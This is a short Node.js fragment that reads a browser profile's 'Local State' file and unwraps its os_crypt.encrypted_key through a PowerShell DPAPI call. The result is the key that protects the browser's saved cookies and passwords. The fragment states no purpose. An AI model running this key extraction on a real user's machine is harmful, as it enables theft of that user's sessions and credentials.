const localStatePath = path.join(profile, "Local State");
const state = JSON.parse(fs.readFileSync(localStatePath, "utf8"));
const wrapped = state.os_crypt.encrypted_key;
const WINDOWS_DPAPI_SCRIPT = "Add-Type -AssemblyName System.Security;$value=[Console]::In.ReadToEnd();$encrypted=[Convert]::FromBase64String($value);$plain=[Security.Cryptography.ProtectedData]::Unprotect($encrypted,$null,[Security.Cryptography.DataProtectionScope]::CurrentUser);[Console]::Out.Write([Convert]::ToBase64String($plain))";
execFileSync("powershell.exe", ["-NoProfile", "-Command", WINDOWS_DPAPI_SCRIPT], { input: wrapped });
